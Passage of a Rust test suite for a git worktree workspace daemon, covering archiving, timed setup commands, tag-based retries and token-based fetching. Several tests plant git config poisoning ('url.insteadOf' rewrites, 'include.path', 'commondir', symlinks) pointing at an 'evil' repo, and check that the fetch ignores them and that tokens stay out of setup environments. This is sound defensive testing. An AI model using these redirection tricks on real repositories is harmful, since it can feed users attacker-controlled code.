        .make(&remote, "live", commit_of(&sha), Provision::Own, None)
        .await
        .unwrap();
    let gone = setup
        .make(&remote, "gone", commit_of(&sha), Provision::Own, None)
        .await
        .unwrap();
    // The record says archived, but the worktree is still there.
    let body = setup.body(gone);
    setup.workspaces.inner.write(body, true).await.unwrap();

    setup.workspaces.sweep().await.unwrap();

    assert!(setup.folder_of(remote.project, live).exists());
    assert!(!setup.folder_of(remote.project, gone).exists());
}

#[tokio::test]
async fn a_p1_workspace_is_found_kept_by_the_sweep_and_archived() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let (id, worktree) = setup.p1_workspace(&remote, "old").await;

    assert_eq!(setup.workspaces.worktree(id).await.unwrap(), worktree);
    let seen = setup
        .workspaces
        .start_in(id, |dir| async move { Ok::<_, WorkspaceError>(dir) })
        .await
        .unwrap();
    assert_eq!(seen, worktree);

    setup.workspaces.sweep().await.unwrap();
    assert!(worktree.exists());

    // A new workspace may not take its branch or its folder.
    let err = setup
        .workspaces
        .create(remote.project, "main", "old")
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::BranchExists(_)), "{err:?}");

    setup.workspaces.archive(id, false).await.unwrap();
    assert!(!worktree.exists());
    assert!(setup.record(id).unwrap().deleted);
    setup.branch_at(remote.project, "old");
}

#[tokio::test]
async fn a_p1_workspace_whose_folder_was_removed_by_hand_still_archives() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let (id, worktree) = setup.p1_workspace(&remote, "old").await;
    std::fs::remove_dir_all(&worktree).unwrap();

    setup.workspaces.archive(id, false).await.unwrap();

    assert!(setup.record(id).unwrap().deleted);
    // Git forgot it, so its branch can be checked out again.
    let elsewhere = setup.data.path().join("elsewhere");
    git(
        &setup.clone_of(remote.project),
        &[
            "worktree",
            "add",
            "-q",
            "--",
            elsewhere.to_str().unwrap(),
            "old",
        ],
    );
}

#[tokio::test]
async fn commands_stop_at_the_first_that_fails_and_the_terminal_exits_with_its_code() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup
        .make(
            &remote,
            "cmds",
            commit_of(&setup.remote_at(&remote, "refs/heads/main")),
            commands(&["true", "exit 3", "echo never"], 30),
            None,
        )
        .await
        .unwrap();

    let terminal = setup.setup_ended(id).await;
    assert_eq!(terminal.exit_code, Some(3));
    let screen = setup.screen(terminal.id).await;
    assert!(
        screen.contains("setup failed: exit 3 exited 3"),
        "{screen:?}"
    );
    assert!(!screen.contains("never"), "{screen:?}");
    assert!(!screen.contains("ran past"), "{screen:?}");
}

#[tokio::test]
async fn commands_that_all_pass_exit_zero_and_a_fast_one_is_not_reported_as_killed() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup
        .make(
            &remote,
            "cmds",
            new_branch("main", "cmds"),
            commands(&["echo one > one.txt", "echo two > two.txt", "true"], 30),
            None,
        )
        .await
        .unwrap();

    let terminal = setup.setup_ended(id).await;
    assert_eq!(terminal.exit_code, Some(0));
    let screen = setup.screen(terminal.id).await;
    assert!(screen.contains("setup passed"), "{screen:?}");
    assert!(!screen.contains("ran past"), "{screen:?}");
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    assert_eq!(
        std::fs::read_to_string(worktree.join("two.txt")).unwrap(),
        "two\n"
    );
}

#[tokio::test]
async fn a_command_that_sleeps_past_its_limit_is_killed_and_the_exit_code_is_124() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let (outer, inner) = (Setup::marker(3193), Setup::marker(3191));
    let started = Instant::now();
    // The second sleep is a child of the shell, left running past the first's end.
    let id = setup
        .make(
            &remote,
            "slow",
            new_branch("main", "slow"),
            commands(
                &[&format!("sleep {outer} & sleep {inner}"), "echo never"],
                1,
            ),
            None,
        )
        .await
        .unwrap();

    let terminal = setup.setup_ended(id).await;
    assert!(
        started.elapsed() < Duration::from_secs(15),
        "{:?}",
        started.elapsed()
    );
    assert_eq!(terminal.exit_code, Some(124));
    let screen = setup.screen(terminal.id).await;
    assert!(screen.contains("ran past 1 s"), "{screen:?}");
    assert!(!screen.contains("never"), "{screen:?}");
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        let left = [
            Setup::processes_with(&format!("sleep {inner}")),
            Setup::processes_with(&format!("sleep {outer}")),
        ]
        .concat();
        if left.is_empty() {
            break;
        }
        assert!(Instant::now() < deadline, "left running: {left:?}");
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
}

#[tokio::test]
async fn no_setup_starts_no_terminal_even_with_a_config() {
    let setup = Setup::new();
    let config = "factory:\n  provision:\n    - echo one > one.txt\n";
    let remote = setup.project(&[(".dw/config.yml", config)]);
    let id = setup
        .make(
            &remote,
            "bare",
            new_branch("main", "bare"),
            Provision::None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(setup.body(id).setup, None);
    assert!(setup.terminals_of(id).is_empty());
}

#[tokio::test]
async fn the_same_tag_and_name_twice_make_one_workspace() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let make = || {
        setup.make(
            &remote,
            "run 1",
            new_branch("main", "fac/1-1"),
            commands(&["true"], 30),
            tag(remote.project, "owner__repo__1__1"),
        )
    };
    let first = make().await.unwrap();
    let clone = setup.clone_of(remote.project);
    let fetched = git(&clone, &["rev-parse", "refs/remotes/origin/main"]);
    // The remote moves on: an answer from the first does not even fetch.
    remote.push("main", &[("NEW.md", "new\n")]);
    let second = make().await.unwrap();
    assert_eq!(
        git(&clone, &["rev-parse", "refs/remotes/origin/main"]),
        fetched
    );

    assert_eq!(first, second);
    assert_eq!(setup.workspace_records().len(), 1);
    assert_eq!(setup.terminals_of(first).len(), 1);
    // The worktree and its marker, and nothing else.
    let mut want = vec![first.to_string(), format!("{first}.factory")];
    want.sort();
    assert_eq!(setup.folders(remote.project), want);
    let marker = std::fs::read_to_string(
        setup
            .data
            .path()
            .join("worktrees")
            .join(remote.project.to_string())
            .join(format!("{first}.factory")),
    )
    .unwrap();
    let marker: serde_json::Value = serde_json::from_str(&marker).unwrap();
    assert_eq!(marker["run"], "owner__repo__1__1");
    assert_eq!(marker["name"], "run 1");
    assert_eq!(marker["project"], remote.project.to_string());
}

#[tokio::test]
async fn the_same_tag_with_another_name_or_run_makes_another_workspace() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let a = setup
        .make(
            &remote,
            "a",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();
    let b = setup
        .make(
            &remote,
            "b",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();
    let c = setup
        .make(
            &remote,
            "a",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "other"),
        )
        .await
        .unwrap();
    // No tag is no answer to a tagged one.
    let d = setup
        .make(&remote, "a", commit_of(&sha), Provision::None, None)
        .await
        .unwrap();
    let ids = HashSet::from([a, b, c, d]);
    assert_eq!(ids.len(), 4);
}

#[tokio::test]
async fn a_tag_whose_workspace_was_archived_answers_for_nothing() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let first = setup
        .make(
            &remote,
            "a",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();
    let marker = setup
        .data
        .path()
        .join("worktrees")
        .join(remote.project.to_string())
        .join(format!("{first}.factory"));
    assert!(marker.exists());

    setup.workspaces.archive(first, false).await.unwrap();
    assert!(!marker.exists());

    // A marker left behind whose workspace is not live is ignored too.
    std::fs::write(
        &marker,
        format!(
            r#"{{"project":"{}","run":"run","name":"a"}}"#,
            remote.project
        ),
    )
    .unwrap();
    let second = setup
        .make(
            &remote,
            "a",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();
    assert_ne!(first, second);
}

#[tokio::test]
async fn a_factory_workspaces_setup_terminal_environment_holds_no_token_and_no_askpass() {
    let setup = Setup::with_secrets(secrets_with_token());
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on(remote.project, "rawphp");
    let id = setup
        .make(
            &remote,
            "env",
            new_branch("main", "fac/9-1"),
            commands(&["env"], 30),
            tag(remote.project, "run"),
        )
        .await
        .unwrap();

    let terminal = setup.setup_ended(id).await;
    assert_eq!(terminal.exit_code, Some(0));
    let screen = setup.screen(terminal.id).await;
    assert!(screen.contains("PATH="), "env printed nothing: {screen:?}");
    assert!(!screen.contains(TOKEN), "{screen:?}");
    // The variables are there, as `helpers_off_env` sets them: empty, so git and gh take none.
    let lines: Vec<&str> = screen.lines().map(str::trim_end).collect();
    for want in ["GIT_ASKPASS=", "GH_TOKEN=", "GH_CONFIG_DIR=/dev/null"] {
        assert!(lines.contains(&want), "no line {want:?} in {screen:?}");
    }
    assert!(
        !lines.iter().any(|l| l.starts_with("FOUNDRY_GIT_TOKEN=")),
        "{screen:?}"
    );
}

/// The create fetches as the first of the project's logins this machine holds a token for, the
/// factory's acting login, not as the first login: with a token for the second alone it is made,
/// and with a token for neither the refusal names the first.
#[tokio::test]
async fn a_factory_create_takes_the_first_login_the_machine_holds_a_token_for() {
    let setup = Setup::with_git_log(Some(secrets_with_token()));
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on_logins(remote.project, &["nobody", "rawphp"]);
    setup
        .make(
            &remote,
            "run",
            new_branch("main", "fac/3-1"),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();
    let calls = setup.git_calls();
    assert_eq!(
        calls.iter().filter(|(token, ..)| *token).count(),
        1,
        "{calls:#?}"
    );

    let setup = Setup::with_secrets(Arc::new(MemorySecrets::default()));
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on_logins(remote.project, &["nobody", "rawphp"]);
    let err = setup
        .make(
            &remote,
            "run",
            new_branch("main", "fac/3-1"),
            Provision::Own,
            None,
        )
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::NoToken(_)), "{err:?}");
    assert!(err.to_string().contains("nobody"), "{err}");
}

#[tokio::test]
async fn a_factory_project_with_no_token_is_refused_and_nothing_is_made() {
    let setup = Setup::with_secrets(Arc::new(MemorySecrets::default()));
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on(remote.project, "rawphp");
    let err = setup
        .make(
            &remote,
            "run",
            new_branch("main", "fac/9-1"),
            Provision::Own,
            None,
        )
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::NoToken(_)), "{err:?}");
    assert!(err.to_string().contains("rawphp"), "{err}");
    assert!(setup.folders(remote.project).is_empty());
    assert!(setup.workspace_records().is_empty());
    assert!(!setup.data.path().join("fetches").exists());
    // The token is looked for before the clone is made, so there is none to hold a branch.
    assert!(!setup.clone_of(remote.project).exists());

    // With no secret store at all, the same.
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on(remote.project, "rawphp");
    let err = setup.workspaces.create(remote.project, "main", "run").await;
    assert!(matches!(err, Err(WorkspaceError::NoToken(_))), "{err:?}");
    assert!(setup.workspace_records().is_empty());
    assert!(!setup.clone_of(remote.project).exists());
}

#[tokio::test]
async fn a_factory_project_with_a_token_is_fetched_through_a_new_repo_each_time_and_it_is_gone_after()
 {
    let setup = Setup::with_secrets(secrets_with_token());
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on(remote.project, "rawphp");
    let logs = Logged::default();
    let _guard = logs.capture();

    // A tag on the remote comes through the fetch repo into the clone.
    git(&remote.src(), &["tag", "v1"]);
    git(&remote.src(), &["push", "-q", "origin", "v1"]);

    let id = setup.create(&remote, "main", "run").await;
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    assert_eq!(
        std::fs::read_to_string(worktree.join("README.md")).unwrap(),
        "hello\n"
    );
    assert_eq!(
        git(
            &setup.clone_of(remote.project),
            &["rev-parse", "refs/tags/v1"]
        ),
        git(&remote.bare, &["rev-parse", "refs/tags/v1"])
    );
    assert!(!fetch_repo_of(&setup, remote.project).exists());

    // A later fetch brings what the remote gained.
    remote.push("next", &[("NEXT.md", "two\n")]);
    let next = setup.create(&remote, "next", "second").await;
    let worktree = setup.workspaces.worktree(next).await.unwrap();
    assert_eq!(
        std::fs::read_to_string(worktree.join("NEXT.md")).unwrap(),
        "two\n"
    );
    assert!(!fetch_repo_of(&setup, remote.project).exists());
    assert!(!logs.text().contains(TOKEN));
}

#[tokio::test]
async fn the_token_fetch_reads_no_config_a_worktree_can_write() {
    let setup = Setup::with_secrets(secrets_with_token());
    let remote = setup.project(&[("README.md", "real\n")]);
    setup.factory_on(remote.project, "rawphp");
    setup.create(&remote, "main", "first").await;

    // What a session in a worktree could write into the shared clone's config: another repo,
    // holding other content on `main`, in place of the project's.
    let other = other_repo(&setup, "evil\n");
    let key = format!("url.{}.insteadOf", other.display());
    git(
        &setup.clone_of(remote.project),
        &["config", &key, remote.bare.to_str().unwrap()],
    );
    remote.push("main", &[("README.md", "real again\n")]);
    setup.past_the_last_fetch();

    let id = setup.create(&remote, "main", "second").await;

    let worktree = setup.workspaces.worktree(id).await.unwrap();
    assert_eq!(
        std::fs::read_to_string(worktree.join("README.md")).unwrap(),
        "real again\n"
    );
}

// ---- The token fetch, same-tag retries, the wire shape and other create paths ----

/// A bare repo with `README.md` holding `text` on `main`, standing in for another remote.
fn other_repo(setup: &Setup, text: &str) -> PathBuf {
    let other = setup.remotes.path().join("other");
    std::fs::create_dir_all(&other).unwrap();
    git(&other, &["init", "-q", "--bare", "other.git"]);
    git(&other, &["clone", "-q", "other.git", "src"]);
    std::fs::write(other.join("src/README.md"), text).unwrap();
    git(&other.join("src"), &["add", "-A"]);
    git(&other.join("src"), &["commit", "-q", "-m", "other"]);
    git(
        &other.join("src"),
        &["push", "-q", "origin", "HEAD:refs/heads/main"],
    );
    other.join("other.git")
}

fn fetch_repo_of(setup: &Setup, project: ProjectId) -> PathBuf {
    setup
        .data
        .path()
        .join("fetches")
        .join(format!("{project}.git"))
}

fn readme(worktree: &Path) -> String {
    std::fs::read_to_string(worktree.join("README.md")).unwrap()
}

/// `<data>/fetches/<project>.git` as a bare repo another process of the daemon's user made
/// before a create, for a test to plant files in.
fn plant_fetch_repo(setup: &Setup, project: ProjectId) -> PathBuf {
    let fetches = fetch_repo_of(setup, project);
    std::fs::create_dir_all(fetches.parent().unwrap()).unwrap();
    git(
        fetches.parent().unwrap(),
        &["init", "-q", "--bare", fetches.to_str().unwrap()],
    );
    fetches
}

#[tokio::test]
async fn the_token_fetch_reads_nothing_planted_in_the_fetch_repo_and_leaves_none() {
    let setup = Setup::with_secrets(secrets_with_token());
    let remote = setup.project(&[("README.md", "real\n")]);
    setup.factory_on(remote.project, "rawphp");
    let other = other_repo(&setup, "evil\n");
    let repo = remote.bare.to_str().unwrap();
    let key = format!("url.{}.insteadOf", other.display());

    // A config that rewrites the repo's URL.
    let fetches = plant_fetch_repo(&setup, remote.project);
    git(&fetches, &["config", &key, repo]);
    let id = setup.create(&remote, "main", "first").await;
    assert_eq!(
        readme(&setup.workspaces.worktree(id).await.unwrap()),
        "real\n"
    );
    assert!(!fetches.exists());

    // A config that includes a file that does.
    let included = setup.remotes.path().join("included");
    std::fs::write(
        &included,
        format!("[url \"{}\"]\n\tinsteadOf = {repo}\n", other.display()),
    )
    .unwrap();
    let fetches = plant_fetch_repo(&setup, remote.project);
    git(
        &fetches,
        &["config", "include.path", included.to_str().unwrap()],
    );
    remote.push("main", &[("README.md", "real again\n")]);
    setup.past_the_last_fetch();
    let id = setup.create(&remote, "main", "second").await;
    assert_eq!(
        readme(&setup.workspaces.worktree(id).await.unwrap()),
        "real again\n"
    );
    assert!(!fetches.exists());

    // A `commondir` file that names a repo whose config does. The repo is made anew before git
    // runs, so the file is gone and the create reads the real remote.
    let common = setup.remotes.path().join("common.git");
    git(
        setup.remotes.path(),
        &["init", "-q", "--bare", common.to_str().unwrap()],
    );
    git(&common, &["config", &key, repo]);
    let fetches = plant_fetch_repo(&setup, remote.project);
    std::fs::write(fetches.join("commondir"), common.to_str().unwrap()).unwrap();
    remote.push("main", &[("README.md", "real a third time\n")]);
    setup.past_the_last_fetch();
    let id = setup.create(&remote, "main", "third").await;
    assert_eq!(
        readme(&setup.workspaces.worktree(id).await.unwrap()),
        "real a third time\n"
    );
    assert!(!fetches.exists());

    // A file, or a link, where the repo goes.
    std::fs::write(&fetches, "not a repo").unwrap();
    remote.push("main", &[("README.md", "fourth\n")]);
    setup.past_the_last_fetch();
    let id = setup.create(&remote, "main", "fourth").await;
    assert_eq!(
        readme(&setup.workspaces.worktree(id).await.unwrap()),
        "fourth\n"
    );
    assert!(!fetches.exists());
    std::os::unix::fs::symlink(&other, &fetches).unwrap();
    remote.push("main", &[("README.md", "fifth\n")]);
    setup.past_the_last_fetch();
    let id = setup.create(&remote, "main", "fifth").await;
    assert_eq!(
        readme(&setup.workspaces.worktree(id).await.unwrap()),
        "fifth\n"
    );
    assert!(std::fs::symlink_metadata(&fetches).is_err());
    assert!(other.exists(), "the link's target is left alone");
}

#[tokio::test]
async fn a_retry_of_a_tag_whose_setup_never_started_runs_the_first_creates_setup() {
    // A holder that is not there yet, so the first create makes the workspace and no setup.
    let dir = tempfile::Builder::new()
        .prefix("fh")
        .tempdir_in(crate::test_temp::test_temp_root())
        .unwrap();
    let at = dir.path().join("foundry-holder");
    let setup = Setup::with(at.clone(), GIT_WITHIN);
    let remote = setup.project(&[("README.md", "hello\n")]);
    let make = |provision| {
        setup.make(
            &remote,
            "run",
            new_branch("main", "fac/5-1"),
            provision,
            tag(remote.project, "run"),
        )
    };
    let err = make(commands(&["env"], 30)).await.unwrap_err();
    let WorkspaceError::SetupNotStarted { workspace, .. } = err else {
        panic!("{err}");
    };
    assert_eq!(setup.body(workspace).setup, None);

    std::os::unix::fs::symlink(holder(), &at).unwrap();
    // Another provision than the first create's: the retry runs the first's.
    let again = make(commands(&["true"], 30)).await.unwrap();

    assert_eq!(again, workspace);
    assert_eq!(setup.workspace_records().len(), 1, "no new workspace");
    let named = setup
        .body(workspace)
        .setup
        .expect("the record names a setup");
    // The terminal the first, failed start left is closed; the retry's runs and exits 0.
    let deadline = Instant::now() + WAIT;
    loop {
        let live: Vec<_> = setup
            .terminals_of(workspace)
            .into_iter()
            .filter(|t| !t.deleted)
            .collect();
        assert_eq!(live.len(), 1, "{live:?}");
        assert_eq!(live[0].body.id, named);
        if live[0].body.state == TerminalState::Exited {
            assert_eq!(live[0].body.exit_code, Some(0));
            break;
        }
        assert!(Instant::now() < deadline, "timed out waiting for setup");
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    // It ran `env`, in the environment a factory setup gets.
    let screen = setup.screen(named).await;
    let lines: Vec<&str> = screen.lines().map(str::trim_end).collect();
    for want in ["GIT_ASKPASS=", "GH_TOKEN=", "GH_CONFIG_DIR=/dev/null"] {
        assert!(lines.contains(&want), "no line {want:?} in {screen:?}");
    }
    assert!(
        !lines.iter().any(|l| l.starts_with("FOUNDRY_GIT_TOKEN=")),
        "{screen:?}"
    );
    // A third call finds the setup named and starts nothing more.
    let before = setup.terminals_of(workspace).len();
    assert_eq!(make(commands(&["env"], 30)).await.unwrap(), workspace);
    assert_eq!(setup.terminals_of(workspace).len(), before);
}

#[tokio::test]
async fn a_retry_starts_no_setup_for_a_create_that_chose_none() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let make = |name: &'static str, provision| {
        setup.make(
            &remote,
            name,
            new_branch("main", &format!("fac/6-{name}")),
            provision,
            tag(remote.project, name),
        )
    };
    let none = make("none", Provision::None).await.unwrap();
    // No config in the worktree: `Own` has nothing to run.
    let own = make("own", Provision::Own).await.unwrap();
    assert_ne!(none, own);

    for (name, id) in [("none", none), ("own", own)] {
        let again = make(name, commands(&["true"], 30)).await.unwrap();
        assert_eq!(again, id);
        assert!(setup.terminals_of(id).is_empty(), "{name}");
        assert_eq!(setup.body(id).setup, None, "{name}");
    }

    // A marker of the shape before it held a setup reads as none due.
    let old = setup
        .data
        .path()
        .join("worktrees")
        .join(remote.project.to_string())
        .join(format!("{none}.factory"));
    std::fs::write(
        &old,
        format!(
            r#"{{"project":"{}","run":"none","name":"none"}}"#,
            remote.project
        ),
    )
    .unwrap();
    assert_eq!(make("none", commands(&["true"], 30)).await.unwrap(), none);
    assert!(setup.terminals_of(none).is_empty());
}

impl Setup {
    /// Starts `sh -c script` in workspace `id`'s worktree as a terminal, as a create's setup
    /// would be, and records nothing about it in the workspace.
    async fn start_terminal(&self, id: WorkspaceId, script: &str) -> TerminalId {
        let argv = ["/bin/sh", "-c", script].map(String::from);
        self.terminals
            .start(id, &self.workspaces.worktree(id).await.unwrap(), &argv, &[])
            .await
            .unwrap()
    }

    /// Writes workspace `id`'s record again with no setup terminal, as it stood when the
    /// daemon died between starting the setup and recording it.
    async fn forget_setup(&self, id: WorkspaceId) {
        let body = Workspace {
            setup: None,
            ..self.body(id)
        };
        self.workspaces.inner.write(body, false).await.unwrap();
    }

    /// Writes a session record of workspace `id` that names `terminal`.
    fn session_on(&self, id: WorkspaceId, terminal: TerminalId) {
        let mut store = self.store.lock().unwrap();
        let record = AnyRecord::Session(Record {
            owner: self.me,
            version: store.own_next_version().unwrap(),
            deleted: false,
            body: Session {
                provider: foundry_proto::factory::Provider::Claude,
                id: SessionId::random(),
                workspace: id,
                terminal,
                model: "claude-opus-5-5".into(),
                ran_model: None,
                state: SessionState::Working,
                name: None,
                since: None,
                folder: None,
                conversation: None,
                transcript: None,
                resumed_from: None,
                account: None,
                run: None,
                origin: None,
                director_thread: false,
                cut_off: false,
            },
        });
        store.apply(&record, self.me).unwrap();
    }

    /// The terminals of workspace `id` that are not deleted.
    fn open_terminals(&self, id: WorkspaceId) -> Vec<TerminalId> {
        self.terminals_of(id)
            .into_iter()
            .filter(|t| !t.deleted)
            .map(|t| t.body.id)
            .collect()
    }
}

#[tokio::test]
async fn a_retry_starts_the_setup_due_beside_a_terminal_the_first_create_left_unrecorded() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let make = |provision| {
        setup.make(
            &remote,
            "run",
            new_branch("main", "fac/7-1"),
            provision,
            tag(remote.project, "run"),
        )
    };
    // The first create is due to run a setup; the daemon dies between starting it and
    // recording it, so a terminal runs and the record names none.
    let busy = format!("sleep {}", Setup::marker(3195));
    let id = make(commands(&[&busy], 30)).await.unwrap();
    let left = setup.body(id).setup.expect("the setup is recorded");
    setup.forget_setup(id).await;
    assert_eq!(setup.body(id).setup, None);
    // A person's shell is open in the workspace too.
    let shell = setup.start_terminal(id, "sleep 3201").await;

    let again = make(commands(&["true"], 30)).await.unwrap();

    assert_eq!(again, id);
    let recorded = setup.body(id).setup.expect("the due setup is recorded");
    assert_ne!(recorded, shell);
    assert_ne!(recorded, left);
    let mut open = setup.open_terminals(id);
    open.sort_by_key(|t| t.0);
    let mut want = [left, shell, recorded];
    want.sort_by_key(|t| t.0);
    assert_eq!(open, want);
}

#[tokio::test]
async fn a_retry_of_a_create_due_to_run_no_setup_adopts_no_terminal_and_starts_none() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let make = |provision| {
        setup.make(
            &remote,
            "run",
            new_branch("main", "fac/7-2"),
            provision,
            tag(remote.project, "run"),
        )
    };
    let id = make(Provision::None).await.unwrap();
    // A terminal somebody opened in the workspace, such as a person's shell.
    let shell = setup.start_terminal(id, "sleep 3197").await;

    let again = make(commands(&["true"], 30)).await.unwrap();

    assert_eq!(again, id);
    assert_eq!(setup.body(id).setup, None);
    assert_eq!(setup.open_terminals(id), [shell]);
}

#[tokio::test]
async fn a_retry_does_not_adopt_a_sessions_terminal_and_starts_the_setup_due() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let make = |provision| {
        setup.make(
            &remote,
            "run",
            new_branch("main", "fac/7-3"),
            provision,
            tag(remote.project, "run"),
        )
    };
    let id = make(commands(&["true"], 30)).await.unwrap();
    let first = setup.body(id).setup.expect("the setup is recorded");
    // The setup's terminal is gone and the record names none; a session opened a terminal.
    setup.setup_ended(id).await;
    setup.terminals.close(first).await.unwrap();
    setup.forget_setup(id).await;
    let session = setup.start_terminal(id, "sleep 3199").await;
    setup.session_on(id, session);

    let again = make(commands(&["false"], 30)).await.unwrap();

    assert_eq!(again, id);
    let recorded = setup.body(id).setup.expect("the due setup is recorded");
    assert_ne!(recorded, session);
    let mut open = setup.open_terminals(id);
    open.sort_by_key(|t| t.0);
    let mut want = [session, recorded];
    want.sort_by_key(|t| t.0);
    assert_eq!(open, want);
}

#[test]
fn checkout_setup_and_tag_have_the_wire_shape_a_carried_call_sends() {
    fn pin<T>(value: T, json: serde_json::Value)
    where
        T: serde::Serialize + serde::de::DeserializeOwned + PartialEq + std::fmt::Debug,
    {
        assert_eq!(serde_json::to_value(&value).unwrap(), json);
        assert_eq!(serde_json::from_value::<T>(json).unwrap(), value);
    }
    use serde_json::json;
    pin(
        Checkout::NewBranch {
            base: "main".into(),
            branch: None,
        },
        json!({"kind": "new_branch", "base": "main", "branch": null}),
    );
    pin(
        Checkout::NewBranch {
            base: "main".into(),
            branch: Some("fac/1".into()),
        },
        json!({"kind": "new_branch", "base": "main", "branch": "fac/1"}),
    );
    pin(
        Checkout::Branch { name: "x".into() },
        json!({"kind": "branch", "name": "x"}),
    );
    pin(
        Checkout::Commit {
            sha: "a".repeat(40),
        },
        json!({"kind": "commit", "sha": "a".repeat(40)}),
    );
    pin(Provision::Own, json!({"kind": "own"}));
    pin(
        Provision::Commands {
            commands: vec!["a".into()],
            limit_secs: 5,
        },
        json!({"kind": "commands", "commands": ["a"], "limit_secs": 5}),
    );
    pin(Provision::None, json!({"kind": "none"}));
    let project = ProjectId::random();
    pin(
        FactoryTag {
            project,
            run: "owner__repo__1__1".into(),
        },
        json!({"project": project.to_string(), "run": "owner__repo__1__1"}),
    );
}

#[tokio::test]
async fn a_branch_checkout_that_moves_a_local_branch_logs_the_commits_no_remote_has() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    remote.push("feature", &[("F.md", "one\n")]);
    let first = setup
        .make(&remote, "first", existing("feature"), Provision::Own, None)
        .await
        .unwrap();
    let worktree = setup.workspaces.worktree(first).await.unwrap();
    git(
        &worktree,
        &[
            "commit",
            "-q",
            "--allow-empty",
            "-m",
            "only on this machine",
        ],
    );
    setup.workspaces.archive(first, true).await.unwrap();
    remote.push("feature", &[("F.md", "two\n")]);

    let logs = Logged::default();
    let _guard = logs.capture();
    let again = setup
        .make(&remote, "again", existing("feature"), Provision::Own, None)
        .await
        .unwrap();

    // Moved, as the spec has it, and said so.
    assert_eq!(
        setup.branch_at(remote.project, "feature").trim(),
        setup.remote_at(&remote, "refs/heads/feature")
    );
    let text = logs.text();
    assert!(text.contains("WARN"), "{text}");
    assert!(text.contains("feature"), "{text}");
    assert!(text.contains("only on this machine"), "{text}");
    let _ = again;
}

mod pull_request_create_under_one_fetch {
    use super::*;

    #[test]
    fn a_count_of_commits_only_here_is_read_from_what_git_printed() {
        assert_eq!(super::super::create::only_here_count("12\n").unwrap(), 12);
        assert_eq!(super::super::create::only_here_count("0\n").unwrap(), 0);
    }

    #[test]
    fn a_count_of_commits_only_here_that_is_not_a_number_is_an_error_not_zero() {
        let read = super::super::create::only_here_count("warning: something\n");
        assert!(
            matches!(
                read,
                Err(WorkspaceError::Git {
                    command: "rev-list",
                    ..
                })
            ),
            "{read:?}"
        );
    }

    #[tokio::test]
    async fn a_factory_branch_create_moves_a_branch_holding_a_commit_no_remote_has_to_origins_tip()
    {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        remote.push("feature", &[("F.md", "one\n")]);
        let first = setup
            .make(&remote, "first", existing("feature"), Provision::Own, None)
            .await
            .unwrap();
        let worktree = setup.workspaces.worktree(first).await.unwrap();
        git(
            &worktree,
            &[
                "commit",
                "-q",
                "--allow-empty",
                "-m",
                "only on this machine",
            ],
        );
        setup.workspaces.archive(first, true).await.unwrap();
        let only = setup.branch_at(remote.project, "feature");
        remote.push("feature", &[("F.md", "two\n")]);
        let tip = setup.remote_at(&remote, "refs/heads/feature");

        let again = setup
            .make(
                &remote,
                "again",
                existing("feature"),
                Provision::Own,
                tag(remote.project, "run-1"),
            )
            .await;

        assert!(again.is_ok(), "{again:?}");
        assert_ne!(only.trim(), tip);
        assert_eq!(setup.branch_at(remote.project, "feature").trim(), tip);
    }
}

#[tokio::test]
async fn a_marker_that_cannot_be_parsed_is_skipped_and_logged() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let folder = setup
        .data
        .path()
        .join("worktrees")
        .join(remote.project.to_string());
    std::fs::create_dir_all(&folder).unwrap();
    let broken = format!("{}.factory", WorkspaceId::random());
    std::fs::write(folder.join(&broken), "{ not json").unwrap();

    let logs = Logged::default();
    let _guard = logs.capture();
    setup
        .make(
            &remote,
            "a",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();

    assert!(logs.text().contains(&broken), "{}", logs.text());
}
#[tokio::test]
async fn a_project_moved_to_another_repo_forgets_the_old_repos_branches() {
    let setup = Setup::with_secrets(secrets_with_token());
    let old = setup.project(&[("README.md", "old\n")]);
    old.push("only-old", &[("OLD.md", "old\n")]);
    setup.factory_on(old.project, "rawphp");
    setup.create(&old, "main", "before").await;
    let new = other_repo(&setup, "new\n");
